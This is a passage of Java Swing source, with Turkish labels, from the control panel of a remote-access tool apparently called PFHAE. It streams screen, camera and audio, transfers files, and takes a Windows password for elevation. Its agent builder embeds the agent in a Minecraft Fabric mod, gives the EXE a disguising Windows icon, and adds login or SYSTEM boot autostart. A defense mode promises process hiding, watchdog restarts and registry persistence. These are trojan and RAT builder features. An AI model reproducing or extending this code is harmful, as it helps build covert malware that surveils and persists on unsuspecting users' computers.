            if (cameraWindow != null && cameraWindow.isDisplayable()) {
                cameraWindow.showFrame(b64);
            }
        });
    }

    /** Agent tarama sonuçlarını checkbox'lı dialog olarak göster. */
    public void showAgentScanResults(String lines, String selfPid) {
        SwingUtilities.invokeLater(() -> {
            if (lines == null || lines.trim().isEmpty()) {
                append("Tarama sonucu: agent bulunamadı.");
                JOptionPane.showMessageDialog(frame, "Karşı bilgisayarda PFHAE agent'ı bulunamadı.",
                        "Agent Tarama", JOptionPane.INFORMATION_MESSAGE);
                return;
            }
            String[] entries = lines.split("\n");
            java.util.List<String[]> items = new java.util.ArrayList<>();
            for (String e : entries) {
                String[] parts = e.split("\t", -1);
                if (parts.length >= 5) items.add(parts);
            }
            if (items.isEmpty()) {
                append("Tarama sonucu: agent bulunamadı.");
                JOptionPane.showMessageDialog(frame, "PFHAE agent'ı bulunamadı.",
                        "Agent Tarama", JOptionPane.INFORMATION_MESSAGE);
                return;
            }

            java.util.List<JCheckBox> checkBoxes = new java.util.ArrayList<>();
            JPanel listPanel = new JPanel();
            listPanel.setLayout(new BoxLayout(listPanel, BoxLayout.Y_AXIS));

            JLabel header = new JLabel("Bulunan agentlar (tarama sonucu):");
            header.setFont(header.getFont().deriveFont(Font.BOLD, 13f));
            header.setBorder(BorderFactory.createEmptyBorder(4, 4, 8, 4));
            listPanel.add(header);

            for (String[] p : items) {
                String pid = p[0];
                String name = p[1];
                String user = p[2];
                String start = p[3];
                String flag = p[4];
                boolean isSelf = "SELF".equals(flag);
                String cmd = p.length > 5 ? p[5] : "";

                JCheckBox cb = new JCheckBox(pid + "  " + name + "  (kullanıcı: " + user + ", başlangıç: " + start + ")"
                        + (isSelf ? "  [*** BU AGENT ***]" : ""));
                cb.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 11));
                cb.setActionCommand(pid);
                if (!isSelf) {
                    checkBoxes.add(cb);
                    listPanel.add(cb);
                } else {
                    cb.setEnabled(false);
                    cb.setSelected(false);
                    listPanel.add(cb);
                }
            }

            // butonlar
            JPanel btnPanel = new JPanel(new FlowLayout(FlowLayout.RIGHT, 6, 4));
            JButton selectAllBtn = new JButton("Tümünü Seç");
            selectAllBtn.addActionListener(e -> {
                for (JCheckBox cb : checkBoxes) cb.setSelected(true);
            });
            JButton deselectAllBtn = new JButton("Seçimi Kaldır");
            deselectAllBtn.addActionListener(e -> {
                for (JCheckBox cb : checkBoxes) cb.setSelected(false);
            });
            JButton destroyBtn = new JButton("Seçili Agentları İmha Et");
            destroyBtn.setForeground(new Color(200, 0, 0));
            destroyBtn.setFont(destroyBtn.getFont().deriveFont(Font.BOLD));
            btnPanel.add(selectAllBtn);
            btnPanel.add(deselectAllBtn);
            btnPanel.add(destroyBtn);

            JScrollPane scroll = new JScrollPane(listPanel);
            scroll.setPreferredSize(new Dimension(600, 300));

            JPanel mainPanel = new JPanel(new BorderLayout());
            mainPanel.add(scroll, BorderLayout.CENTER);
            mainPanel.add(btnPanel, BorderLayout.SOUTH);

            javax.swing.JDialog dialog = new javax.swing.JDialog(frame, "Agent Tarama — Karşı Bilgisayar", true);
            dialog.setContentPane(mainPanel);
            dialog.setDefaultCloseOperation(javax.swing.JDialog.DISPOSE_ON_CLOSE);

            destroyBtn.addActionListener(ev -> {
                java.util.List<String> selectedPids = new java.util.ArrayList<>();
                for (JCheckBox cb : checkBoxes) {
                    if (cb.isSelected()) selectedPids.add(cb.getActionCommand());
                }
                if (selectedPids.isEmpty()) {
                    JOptionPane.showMessageDialog(dialog, "Hiçbir agent seçilmedi.",
                            "Uyarı", JOptionPane.WARNING_MESSAGE);
                    return;
                }
                int confirm = JOptionPane.showConfirmDialog(dialog,
                        selectedPids.size() + " agent sonlandırılacak!\n\n"
                        + "Seçili PID'ler: " + String.join(", ", selectedPids)
                        + "\n\nEmin misiniz?",
                        "İmha Onayı", JOptionPane.YES_NO_OPTION, JOptionPane.WARNING_MESSAGE);
                if (confirm != JOptionPane.YES_OPTION) return;

                String pidStr = String.join(",", selectedPids);
                app.requestAgentKill(pidStr);
                append("İmha komutu gönderildi: PID " + pidStr);
                dialog.dispose();
            });

            dialog.pack();
            dialog.setLocationRelativeTo(frame);
            dialog.setVisible(true);
        });
    }

    private void chooseAndSend() {
        JFileChooser fc = new JFileChooser();
        fc.setDialogTitle("Gönderilecek dosyayı seç");
        if (fc.showOpenDialog(frame) == JFileChooser.APPROVE_OPTION) {
            File selected = fc.getSelectedFile();
            JTextField destField = new JTextField("C:\\Users\\Public", 30);
            destField.setToolTipText("Agent üzerindeki hedef klasör (ör. C:\\Users\\Public)");
            JPanel box = new JPanel(new BorderLayout(4, 4));
            box.add(new JLabel("Gönderilecek dosya: " + selected.getName() + " (" + selected.length() + " bayt)"), BorderLayout.NORTH);
            box.add(new JLabel("Agent üzerindeki hedef klasör:"), BorderLayout.CENTER);
            JPanel destRow = new JPanel(new BorderLayout(4, 0));
            destRow.add(destField, BorderLayout.CENTER);
            JButton browseDest = new JButton("...");
            browseDest.setToolTipText("Agent dosya gezgininden klasör seç");
            browseDest.addActionListener(ev -> {
                String fsPath = fsBrowser.selectedFilePath();
                if (!fsPath.isEmpty()) {
                    java.io.File f = new java.io.File(fsPath);
                    destField.setText(f.isDirectory() ? fsPath : f.getParent() != null ? f.getParent() : fsPath);
                }
            });
            destRow.add(browseDest, BorderLayout.EAST);
            JPanel inputPanel = new JPanel(new BorderLayout(4, 4));
            inputPanel.add(box, BorderLayout.NORTH);
            inputPanel.add(destRow, BorderLayout.CENTER);
            int r = JOptionPane.showConfirmDialog(frame, inputPanel, "Dosya Gönder — Hedef Seç",
                    JOptionPane.OK_CANCEL_OPTION, JOptionPane.PLAIN_MESSAGE);
            if (r == JOptionPane.OK_OPTION) {
                String dest = destField.getText().trim();
                app.sendFile(selected, dest.isEmpty() ? null : dest);
            }
        }
    }

    /** "Dosya Al": dosya gönderdeki gibi karşı cihazın dosya gezegeninden seçtirir.
     * Dosya Tarayıcı sekmesinde bir dosya seçilmişse hedef kayıt yerini sorar;
     * seçilmemişse tarayıcı sekmesine atlar (sandbox adı girmek gerekmez). */
    private void promptAndGet() {
        String sel = fsBrowser.selectedFilePath();
        if (!sel.isEmpty()) {
            JFileChooser fc = new JFileChooser();
            fc.setDialogTitle("Dosyayı kaydet (" + new File(sel).getName() + ")");
            fc.setSelectedFile(new File(new File(sel).getName()));
            if (fc.showSaveDialog(frame) == JFileChooser.APPROVE_OPTION) {
                app.requestFileTo(sel, fc.getSelectedFile().toPath());
                append("Dosya isteniyor: " + sel);
            }
            return;
        }
        if (tabs != null) tabs.setSelectedComponent(fsBrowser);
        fsBrowser.refreshRoot();
        append("Dosya Al: 'Dosya Tarayıcı'da bir dosya seçip İndir...'e basın.");
    }

    /** Şifre girişi penceresi. İptal edilirse null döner. */
    public char[] promptPassword(String title, String prefill) {
        JPasswordField f = new JPasswordField(18);
        if (prefill != null && !prefill.isEmpty()) f.setText(prefill);
        int r = JOptionPane.showConfirmDialog(frame, f, title,
                JOptionPane.OK_CANCEL_OPTION, JOptionPane.PLAIN_MESSAGE);
        if (r != JOptionPane.OK_OPTION) return null;
        return f.getPassword();
    }

    /** Onay penceresi: erişim şifresi + oturum (Windows) şifresi. İptal: null. */
    public String[] promptApproval(String prefillPass) {
        JPasswordField pf = new JPasswordField(18);
        if (prefillPass != null && !prefillPass.isEmpty()) pf.setText(prefillPass);
        JPasswordField spf = new JPasswordField(18);
        JPanel box = new JPanel();
        box.setLayout(new BoxLayout(box, BoxLayout.Y_AXIS));
        box.add(new JLabel("Erişim şifresi (hedef agent):"));
        box.add(pf);
        box.add(Box.createVerticalStrut(8));
        box.add(new JLabel("Oturum (Windows) şifresi — yönetici yükseltme (opsiyonel):"));
        box.add(spf);
        box.add(Box.createVerticalStrut(4));
        box.add(new JLabel("<html><small>Yükseltme denenir ve sonucu bildirilir; başarılıysa "
                + "agent kendini yönetici olarak yeniden başlatır.</small></html>"));
        int r = JOptionPane.showConfirmDialog(frame, box, "Agent Onayı — yönetici yükseltme",
                JOptionPane.OK_CANCEL_OPTION, JOptionPane.PLAIN_MESSAGE);
        if (r != JOptionPane.OK_OPTION) return null;
        return new String[]{new String(pf.getPassword()), new String(spf.getPassword())};
    }

    /** Agent üret çıktı türleri. */
    public enum OutputKind {
        EXE("EXE (paket çalıştırılabilir)"),
        JAR("JAR (java -jar)"),
        MC("MC Modu (Fabric mod içine gömülü)");

        public final String label;

        OutputKind(String label) { this.label = label; }
    }

    /** Agent üret seçenekleri: erişim şifresi + çıktı türü + hedef dizin + başlangıç .bat içeriği. */
    public static final class BuildOptions {
        public final String pass;
        public final String destDir;
        public final OutputKind kind;
        public final String modJar;
        public final String startCmd;
        public final String startB64;
        public final String startName;
        public final String iconFile;
        public final String autostart;
        public final String defense;
        public BuildOptions(String pass, String destDir, OutputKind kind, String modJar) {
            this(pass, destDir, kind, modJar, "", "", "", "", "none", "none");
        }

        public BuildOptions(String pass, String destDir, OutputKind kind, String modJar, String startCmd) {
            this(pass, destDir, kind, modJar, startCmd, "", "", "", "none", "none");
        }

        public BuildOptions(String pass, String destDir, OutputKind kind, String modJar, String startCmd,
                            String startB64, String startName) {
            this(pass, destDir, kind, modJar, startCmd, startB64, startName, "", "none", "none");
        }

        public BuildOptions(String pass, String destDir, OutputKind kind, String modJar, String startCmd,
                            String startB64, String startName, String iconFile) {
            this(pass, destDir, kind, modJar, startCmd, startB64, startName, iconFile, "none", "none");
        }

        public BuildOptions(String pass, String destDir, OutputKind kind, String modJar, String startCmd,
                            String startB64, String startName, String iconFile, String autostart) {
            this(pass, destDir, kind, modJar, startCmd, startB64, startName, iconFile, autostart, "none");
        }

        public BuildOptions(String pass, String destDir, OutputKind kind, String modJar, String startCmd,
                            String startB64, String startName, String iconFile, String autostart, String defense) {
            this.pass = pass;
            this.destDir = destDir;
            this.kind = kind;
            this.modJar = modJar;
            this.startCmd = startCmd == null ? "" : startCmd.trim();
            this.startB64 = startB64 == null ? "" : startB64.trim();
            this.startName = startName == null ? "" : startName.trim();
            this.iconFile = iconFile == null ? "" : iconFile.trim();
            this.autostart = autostart == null ? "none" : autostart.trim();
            this.defense = defense == null ? "none" : defense.trim();
        }
    }

    /** Panel Üret seçenekleri: çıktı türü + hedef dizin + WS adresi + panel id + ikon. */
    public static final class PanelBuildOptions {
        public final OutputKind kind;
        public final String destDir;
        public final String iconFile;
        public final String ws;
        public final String id;
        public PanelBuildOptions(OutputKind kind, String destDir, String iconFile, String ws, String id) {
            this.kind = kind;
            this.destDir = destDir == null ? "" : destDir.trim();
            this.iconFile = iconFile == null ? "" : iconFile.trim();
            this.ws = ws == null ? "" : ws.trim();
            this.id = id == null ? "" : id.trim();
        }
    }

    /** İkon seçim kutusu girdisi: Windows varsayılan ikonu (agent\icons\*.ico) veya özel. */
    private static final class IconChoice {
        final String label;
        final String icoPath;
        IconChoice(String label, String icoPath) {
            this.label = label;
            this.icoPath = icoPath;
        }
        @Override public String toString() { return label; }
    }

    /** Yeniden kullanılabilir EXE ikon seçicisi: Windows varsayılan ikonları veya özel .ico. */
    private static final class IconSelector {
        final JComboBox<IconChoice> iconBox = new JComboBox<>();
        final JPanel icoPanel;
        private final java.util.concurrent.atomic.AtomicReference<String> customIcoRef =
                new java.util.concurrent.atomic.AtomicReference<>("");

        IconSelector(Component parent, File iconsDir) {
            iconBox.addItem(new IconChoice("(Varsayılan ikon)", null));
            if (iconsDir != null && iconsDir.isDirectory()) {
                File[] icos = iconsDir.listFiles((d, n) -> n.toLowerCase().endsWith(".ico"));
                if (icos != null) {
                    java.util.Arrays.sort(icos, java.util.Comparator.comparing(File::getName));
                    for (File f : icos) {
                        iconBox.addItem(new IconChoice("Windows ikonu · " + f.getName(), f.getAbsolutePath()));
                    }
                }
            }
            iconBox.setMaximumSize(new Dimension(Integer.MAX_VALUE, 28));
            iconBox.setRenderer(new DefaultListCellRenderer() {
                @Override
                public Component getListCellRendererComponent(JList<?> list, Object value, int index,
                        boolean isSelected, boolean cellHasFocus) {
                    JLabel l = (JLabel) super.getListCellRendererComponent(
                            list, value, index, isSelected, cellHasFocus);
                    if (value instanceof IconChoice) {
                        IconChoice c = (IconChoice) value;
                        l.setText(c.label);
                        if (c.icoPath == null) {
                            l.setIcon(null);
                        } else {
                            File png = new File(c.icoPath.replaceFirst("(?i)\\.ico$", ".png"));
                            l.setIcon(png.exists() ? new ImageIcon(png.getAbsolutePath()) : null);
                        }
                    }
                    return l;
                }
            });
            JTextField icoField = new JTextField(26);
            icoField.setEditable(false);
            icoField.setToolTipText("EXE çıktısı için ikon: Windows varsayılanı veya seçeceğiniz özel .ico dosyası.");
            JButton icoBrowse = new JButton("Özel .ico...");
            icoBrowse.addActionListener(e -> {
                JFileChooser fc = new JFileChooser();
                fc.setDialogTitle("EXE ikonu olarak kullanılacak .ico dosyasını seç");
                javax.swing.filechooser.FileNameExtensionFilter ft =
                        new javax.swing.filechooser.FileNameExtensionFilter("Windows ikonu (.ico)", "ico");
                fc.setFileFilter(ft);
                if (fc.showOpenDialog(parent) == JFileChooser.APPROVE_OPTION) {
                    File f = fc.getSelectedFile();
                    customIcoRef.set(f.getAbsolutePath());
                    icoField.setText(f.getAbsolutePath());
                    iconBox.setSelectedIndex(0);
                }
            });
            JButton icoClear = new JButton("Temizle");
            icoClear.addActionListener(e -> {
                customIcoRef.set("");
                icoField.setText("");
            });
            icoPanel = new JPanel(new BorderLayout(4, 0));
            icoPanel.add(icoField, BorderLayout.CENTER);
            JPanel icoBtns = new JPanel(new FlowLayout(FlowLayout.RIGHT, 4, 0));
            icoBtns.add(icoBrowse);
            icoBtns.add(icoClear);
            icoPanel.add(icoBtns, BorderLayout.EAST);
        }

        String resolve() {
            String iconFile = customIcoRef.get();
            if (iconFile.isEmpty()) {
                IconChoice sel = (IconChoice) iconBox.getSelectedItem();
                iconFile = (sel != null ? sel.icoPath : "");
            }
            return iconFile;
        }
    }

    public static final String pfhaeCopyright = null; // (ayrılmış)

    private OutputKind pfOutput = OutputKind.EXE;
    private String pfAutostart = "Yok";

    /**
     * .bat baytlarını cmd'in çalıştırabileceği hale getirir: UTF-16 (Unicode)
     * kaydedilmiş .bat'lar cmd tarafından asla çalıştırılamaz (dosya oluşur ama
     * hiçbir satır koşmaz). BOM'lu UTF-16'yı UTF-8'e çevirir.
     */
    private static byte[] batToCmdBytes(byte[] data) {
        if (data == null || data.length < 2) return data;
        boolean utf16Le = (data[0] == (byte) 0xFF && data[1] == (byte) 0xFE);
        boolean utf16Be = (data[0] == (byte) 0xFE && data[1] == (byte) 0xFF);
        if (!utf16Le && !utf16Be) return data;
        try {
            String text = new String(data, java.nio.charset.StandardCharsets.UTF_16);
            if (text.startsWith("\uFEFF")) text = text.substring(1);
            text = text.replace("\r\n", "\n").replace("\n", "\r\n");
            return text.getBytes(java.nio.charset.StandardCharsets.UTF_8);
        } catch (Exception e) {
            return data;
        }
    }

    /** Agent Üret penceresi: şifre + çıktı türü + (mod ise) mod jar + hedef dizin + ikon. İptal: null. */
    public BuildOptions promptBuild(String title, String prefillPass, File iconsDir) {
        JPasswordField pf = new JPasswordField(18);
        if (prefillPass != null && !prefillPass.isEmpty()) pf.setText(prefillPass);
        JComboBox<OutputKind> kindBox = new JComboBox<>(OutputKind.values());
        kindBox.setSelectedItem(pfOutput != null ? pfOutput : OutputKind.EXE);
        JTextField dir = new JTextField(26);
        dir.setToolTipText("Boş bırakılırsa üretilen agent yalnızca agent\\dist ya da agent\\exe altında kalır.");
        JButton browse = new JButton("...");
        browse.addActionListener(e -> {
            JFileChooser fc = new JFileChooser();
            fc.setFileSelectionMode(JFileChooser.DIRECTORIES_ONLY);
            fc.setDialogTitle("Üretilen agent için hedef dizin");
            if (fc.showSaveDialog(frame) == JFileChooser.APPROVE_OPTION) {
                dir.setText(fc.getSelectedFile().getAbsolutePath());
            }
        });
        JPanel row = new JPanel(new BorderLayout(4, 0));
        row.add(dir, BorderLayout.CENTER);
        row.add(browse, BorderLayout.EAST);

JTextField modField = new JTextField(30);
        modField.setEditable(false);
        modField.setToolTipText("Fabric mod jar'ı seçin (ör. pfhaee-1.0.0.jar) — ajan bu moda gömülür.");
        JButton modBrowse = new JButton("Mod jar seç...");
        modBrowse.addActionListener(e -> {
            JFileChooser fc = new JFileChooser();
            fc.setDialogTitle("Ajanın gömüleceği Fabric modu (pfhaee/pfha*) seç");
            if (fc.showOpenDialog(frame) == JFileChooser.APPROVE_OPTION) {
                try {
                    var info = McModEmbed.readInfo(fc.getSelectedFile().toPath());
                    modField.setText(fc.getSelectedFile().getAbsolutePath());
                    String tip = "Mod: " + info.id + " v" + info.version
                            + " | Java " + (info.javaReq == null || info.javaReq.isBlank() ? "?" : info.javaReq)
                            + " | MC " + (info.minecraft == null ? "?" : info.minecraft)
                            + " | " + McModEmbed.javaSuggestion(info.minecraft);
                    JOptionPane.showMessageDialog(frame, tip, "Mod sürümü uygunluğu",
                            JOptionPane.PLAIN_MESSAGE);
                } catch (Exception ex) {
                    append("Mod sürümü okunamadı: " + ex.getMessage());
                }
            }
        });
        JPanel modRow = new JPanel(new BorderLayout(4, 0));
        modRow.add(modField, BorderLayout.CENTER);
        modRow.add(modBrowse, BorderLayout.EAST);
        JLabel modLabel = new JLabel("Mod jar (MC Modu seçilince gerekir):");

        JTextField startField = new JTextField(26);
        startField.setEditable(false);
        startField.setToolTipText("Seçilen .bat ajan çalışınca kendi ayrı görünür penceresinde yürütülür (metinle yazılmaz, dosyadan yüklenir).");
        JButton startBrowse = new JButton("Bat seç...");
        java.util.concurrent.atomic.AtomicReference<String> startB64Ref =
                new java.util.concurrent.atomic.AtomicReference<>("");
        java.util.concurrent.atomic.AtomicReference<String> startNameRef =
                new java.util.concurrent.atomic.AtomicReference<>("");
        startBrowse.addActionListener(e -> {
            JFileChooser fc = new JFileChooser();
            fc.setDialogTitle("Başlangıç .bat dosyasını seç (içerik ajana gömülür)");
            javax.swing.filechooser.FileNameExtensionFilter ft =
                    new javax.swing.filechooser.FileNameExtensionFilter("Toplu iş (.bat)", "bat");
            fc.setFileFilter(ft);
            if (fc.showOpenDialog(frame) == JFileChooser.APPROVE_OPTION) {
                java.io.File f = fc.getSelectedFile();
                try {
                    byte[] data = batToCmdBytes(java.nio.file.Files.readAllBytes(f.toPath()));
                    if (data.length > 5L * 1024 * 1024 * 1024) {
                        append("Bat çok büyük (5GB üstü) — seçilmedi.");
                        return;
                    }
                    startB64Ref.set(java.util.Base64.getEncoder().encodeToString(data));
                    startNameRef.set(f.getName());
                    startField.setText(f.getAbsolutePath() + "  (" + data.length + " bayt)");
                } catch (Exception ex) {
                    append("Bat okunamadı: " + ex.getMessage());
                }
            }
        });
        JButton startClear = new JButton("Temizle");
        startClear.addActionListener(e -> {
            startB64Ref.set("");
            startNameRef.set("");
            startField.setText("");
        });
        JPanel startRow = new JPanel(new BorderLayout(4, 0));
        startRow.add(startField, BorderLayout.CENTER);
        JPanel startBtns = new JPanel(new FlowLayout(FlowLayout.RIGHT, 4, 0));
        startBtns.add(startBrowse);
        startBtns.add(startClear);
        startRow.add(startBtns, BorderLayout.EAST);

        JCheckBox modChk = new JCheckBox("Moda gömülerek üret (Fabric MC modu)");
        modChk.setSelected(pfOutput == OutputKind.MC);

        // --- exe ikonu: Windows varsayılan ikonları (agent\icons) veya özel .ico ---
        IconSelector iconSel = new IconSelector(frame, iconsDir);

        // --- oto başlatma: yok / oturum açılışında (HKCU Run) / boot'ta (SYSTEM görev) ---
        JComboBox<String> autostartBox = new JComboBox<>(new String[]{"Yok", "Oturum açılışında", "Boot'ta (SYSTEM)"});
        autostartBox.setSelectedItem(pfAutostart != null ? pfAutostart : "Oturum açılışında");
        autostartBox.setToolTipText("Oturum açılışında: HKCU Run (yönetici gerekmez). "
                + "Boot'ta: oturum açmadan SYSTEM zamanlanmış görev (kayıt için yönetici ister).");

        JPanel box = new JPanel();
        box.setLayout(new BoxLayout(box, BoxLayout.Y_AXIS));
        box.add(new JLabel("Agent erişim şifresi (hedef bilgisayarda kullanılır):"));
        box.add(pf);
        box.add(Box.createVerticalStrut(8));
        box.add(new JLabel("Çıktı türü: "));
        box.add(kindBox);
        box.add(Box.createVerticalStrut(8));
        box.add(new JLabel("Hedef dizin (şifreli manifest ile kopyalanır):"));
        box.add(row);
        box.add(Box.createVerticalStrut(6));
        box.add(new JLabel("Başlangıç .bat (ajan çalışınca kendi penceresinde yürütülür):"));
        box.add(startRow);
        box.add(Box.createVerticalStrut(6));
        box.add(new JLabel("EXE ikonu (varsayılan Windows ikonu veya özel .ico):"));
        box.add(iconSel.iconBox);
        box.add(iconSel.icoPanel);
        box.add(Box.createVerticalStrut(6));
        box.add(new JLabel("Oto başlatma:"));
        box.add(autostartBox);
        box.add(Box.createVerticalStrut(6));
        box.add(new JLabel("Askeri Savunma Modu:"));
        JComboBox<String> defenseBox = new JComboBox<>(
                new String[]{"Yok", "Nöbetçi (Watchdog)", "Savaş (Tam Koruma)"});
        defenseBox.setSelectedItem("Yok");
        defenseBox.setToolTipText("Nöbetçi: agent öldürülünce otomatik yeniden başlatır + dosya bütünlüğü.\n"
                + "Savaş: tüm korumalar + process gizleme + çift instance + registry persistence.");
        box.add(defenseBox);
        box.add(Box.createVerticalStrut(6));
        box.add(modChk);
        box.add(modLabel);
        box.add(modRow);

        int r = JOptionPane.showConfirmDialog(frame, box, title,
                JOptionPane.OK_CANCEL_OPTION, JOptionPane.PLAIN_MESSAGE);
        if (r != JOptionPane.OK_OPTION) return null;
        OutputKind kind = (OutputKind) kindBox.getSelectedItem();
        boolean wantMc = modChk.isSelected() || kind == OutputKind.MC;
        String modJar = wantMc ? modField.getText().trim() : "";
        if (wantMc && modJar.isEmpty()) {
            append("Mod gömme için bir Fabric mod jar'ı seçilmedi — üretilmedi.");
            return null;
        }
        if (wantMc) kind = OutputKind.MC;
        pfOutput = kind;
        String autostart = "none";
        Object as = autostartBox.getSelectedItem();
        if ("Oturum açılışında".equals(as)) autostart = "login";
        else if ("Boot'ta (SYSTEM)".equals(as)) autostart = "boot";
        pfAutostart = (String) as;
        String defense = "none";
        Object df = defenseBox.getSelectedItem();
        if ("Nöbetçi (Watchdog)".equals(df)) defense = "watchdog";
        else if ("Savaş (Tam Koruma)".equals(df)) defense = "fortress";
        return new BuildOptions(new String(pf.getPassword()), dir.getText().trim(), kind,
                modJar, "", startB64Ref.get(), startNameRef.get(), iconSel.resolve(), autostart, defense);
    }

    /** Panel Üret penceresi: çıktı türü + hedef dizin + WS + panel id + ikon. İptal: null. */
    public PanelBuildOptions promptPanelBuild(String title, String prefillWs, String prefillId, File iconsDir) {
        JComboBox<OutputKind> kindBox = new JComboBox<>(new OutputKind[]{OutputKind.EXE, OutputKind.JAR});
        kindBox.setSelectedItem(pfOutput != null ? pfOutput : OutputKind.EXE);
        JTextField ws = new JTextField(26);
        if (prefillWs != null && !prefillWs.isEmpty()) ws.setText(prefillWs);
        ws.setToolTipText("Üretilen panelin bağlanacağı WS adresi (boş = varsayılan).");
        JTextField id = new JTextField(10);
        if (prefillId != null && !prefillId.isEmpty()) id.setText(prefillId);
        id.setToolTipText("Panel kimliği (boş = P1).");
        JTextField dir = new JTextField(26);
        dir.setToolTipText("Boş bırakılırsa üretilen panel yalnızca panel\\dist altında kalır.");
        JButton browse = new JButton("...");
        browse.addActionListener(e -> {
            JFileChooser fc = new JFileChooser();
            fc.setFileSelectionMode(JFileChooser.DIRECTORIES_ONLY);
            fc.setDialogTitle("Üretilen panel için hedef dizin");
            if (fc.showSaveDialog(frame) == JFileChooser.APPROVE_OPTION) {
                dir.setText(fc.getSelectedFile().getAbsolutePath());
            }
        });
        JPanel row = new JPanel(new BorderLayout(4, 0));
        row.add(dir, BorderLayout.CENTER);
        row.add(browse, BorderLayout.EAST);

        IconSelector iconSel = new IconSelector(frame, iconsDir);

        JPanel box = new JPanel();
        box.setLayout(new BoxLayout(box, BoxLayout.Y_AXIS));
        box.add(new JLabel("Çıktı türü: "));
        box.add(kindBox);
        box.add(Box.createVerticalStrut(8));
        box.add(new JLabel("WS adresi:"));
        box.add(ws);
        box.add(Box.createVerticalStrut(6));
        box.add(new JLabel("Panel kimliği:"));
        box.add(id);
        box.add(Box.createVerticalStrut(6));
        box.add(new JLabel("Hedef dizin (manifest ile kopyalanır):"));
        box.add(row);
        box.add(Box.createVerticalStrut(6));
        box.add(new JLabel("EXE ikonu (varsayılan Windows ikonu veya özel .ico):"));
        box.add(iconSel.iconBox);
        box.add(iconSel.icoPanel);

        int r = JOptionPane.showConfirmDialog(frame, box, title,
                JOptionPane.OK_CANCEL_OPTION, JOptionPane.PLAIN_MESSAGE);
        if (r != JOptionPane.OK_OPTION) return null;
        OutputKind kind = (OutputKind) kindBox.getSelectedItem();
        pfOutput = kind;
        return new PanelBuildOptions(kind, dir.getText(), iconSel.resolve(),
                ws.getText(), id.getText());
    }

    /** Agent'tan gelen ekran görüntüsünü canlı görünüme besler (tek seferlik veya canlı). */
    public void showScreen(String base64, int sw, int sh, boolean blank, boolean headless) {
        showScreen(base64, sw, sh, blank, headless, -1, -1);
    }

    public void showScreen(String base64, int sw, int sh, boolean blank, boolean headless,
                           int mx, int my) {
        SwingUtilities.invokeLater(() -> {
            try {
                byte[] bytes = Base64.getDecoder().decode(base64);
                BufferedImage img = ImageIO.read(new ByteArrayInputStream(bytes));
                if (img == null) { append("Ekran çözümlenemedi"); return; }
                screenView.update(img, sw, sh, blank, headless);
                screenView.setCursor(mx, my);
                append("Ekran görüntüsü: " + sw + "x" + sh + (blank ? " [BOŞ]" : ""));
            } catch (Exception e) {
                append("Ekran gösterilemedi: " + e.getMessage());
            }
        });
    }

    private void chooseAndPlayMidi() {
        JFileChooser fc = new JFileChooser();
        fc.setDialogTitle("Karşı cihazda çalınacak MIDI dosyasını seç");
        if (fc.showOpenDialog(frame) == JFileChooser.APPROVE_OPTION) {
            app.playMidi(fc.getSelectedFile());
        }
    }

    /** Canlı yayın penceresini açar (yalnızca bir tane). */
    public void openLiveWindow(String target) {
        SwingUtilities.invokeLater(() -> {
            if (liveWindow != null && liveWindow.isDisplayable()) {
                liveWindow.toFront();
                return;
            }
            liveWindow = new LiveWindow(app, target);
            liveWindow.setVisible(true);
        });
    }

    public void openPianoWindow() {
        SwingUtilities.invokeLater(() -> new PianoWindow(app).setVisible(true));
    }

    /** Faz 3 — sunucu yönetim penceresini açar (yalnızca tek). */
    public void openServerWindow() {
        SwingUtilities.invokeLater(() -> {
            app.requestServerInfo();
            if (serverWindow != null && serverWindow.isDisplayable()) {
                serverWindow.toFront();
                return;
            }
            serverWindow = new ServerWindow(app);
            serverWindow.setVisible(true);
        });
    }

    /** Faz 3 — server_stat mesajını pencerede gösterir (açık değilse pas geçilir). */
    public void updateServer(Map<String, String> fields) {
        SwingUtilities.invokeLater(() -> {
            if (serverWindow == null || !serverWindow.isDisplayable()) return;
            serverWindow.updateServer(fields);
        });
    }

    /** Faz 3 — server_log mesajını pencerenin günlüğüne ekler. */
    public void updateServerLog(String lines) {
        SwingUtilities.invokeLater(() -> {
            if (serverWindow == null || !serverWindow.isDisplayable()) return;
            serverWindow.appendServerLog(lines);
        });
    }

    public void updateMonitors(java.util.List<String> names, String current) {
        SwingUtilities.invokeLater(() -> {
            if (liveWindow != null && liveWindow.isDisplayable()) {
                liveWindow.setMonitors(names, current);
            }
        });
    }

    public void setMonitorSelected(String current) {
        SwingUtilities.invokeLater(() -> {
            if (liveWindow != null && liveWindow.isDisplayable()) {
                liveWindow.setMonitorSelected(current);
            }
        });
    }

    public void setAudioState(boolean on) {
        SwingUtilities.invokeLater(() -> {
            if (liveWindow != null && liveWindow.isDisplayable()) {
                liveWindow.setAudioState(on);
            }
            if (on) audioPlayer.start();
            else audioPlayer.stop();
        });
    }

    public void feedAudio(byte[] pcm) {
        audioPlayer.feed(pcm);
    }

    public void closeLiveWindow() {
        SwingUtilities.invokeLater(() -> {
            if (liveWindow != null) {
                liveWindow.dispose();
                liveWindow = null;
            }
            audioPlayer.stop();
            if (liveBtn != null) liveBtn.setText("Canlı");
        });
    }

    /** Canlı yayından gelen kareyi ayrı pencereye koyar. */
    public void showLiveFrame(String base64, int sw, int sh, boolean blank, boolean headless) {
        showLiveFrame(base64, sw, sh, blank, headless, -1, -1);
    }

    public void showLiveFrame(String base64, int sw, int sh, boolean blank, boolean headless,
                              int mx, int my) {
        SwingUtilities.invokeLater(() -> {
            if (liveWindow == null || !liveWindow.isDisplayable()) return;
            try {
                byte[] bytes = Base64.getDecoder().decode(base64);
                BufferedImage img = ImageIO.read(new ByteArrayInputStream(bytes));
                if (img != null) liveWindow.showFrame(img, sw, sh, blank, headless, mx, my);
            } catch (Exception ignored) {
            }
        });
    }

    /** Kontrol sekmesindeki Terminal alanına satır ekler; ana terminale de düşer. */
    public void appendTerminal(String line) {
        SwingUtilities.invokeLater(() -> {
            if (terminalArea != null) {
                terminalArea.append(line + "\n");
                terminalArea.setCaretPosition(terminalArea.getDocument().getLength());
            }
            if (log != null) {
                log.append(line + "\n");
                log.setCaretPosition(log.getDocument().getLength());
            }
        });
    }

    public void append(String line) {
        SwingUtilities.invokeLater(() -> {
            log.append("[" + new SimpleDateFormat("HH:mm:ss").format(new Date()) + "] " + line + "\n");
            log.setCaretPosition(log.getDocument().getLength());
            status.setText(line);
            updateButtons();
        });
    }

    /** Butonların etkinlik koşullarını uygular:
     *  - "Onay İste": bağlı VE makine seçili VE kontrol yok iken
     *  - Kontrol gerektiren butonlar (Ekran/Canlı/fare/klavye/dosya vb.):
     *    yalnızca bağlı VE kontrol var iken — onay yokken kapalıdır, yanlışlıkla
     *    yetkisiz istek gönderilmez. */
    public void updateButtons() {
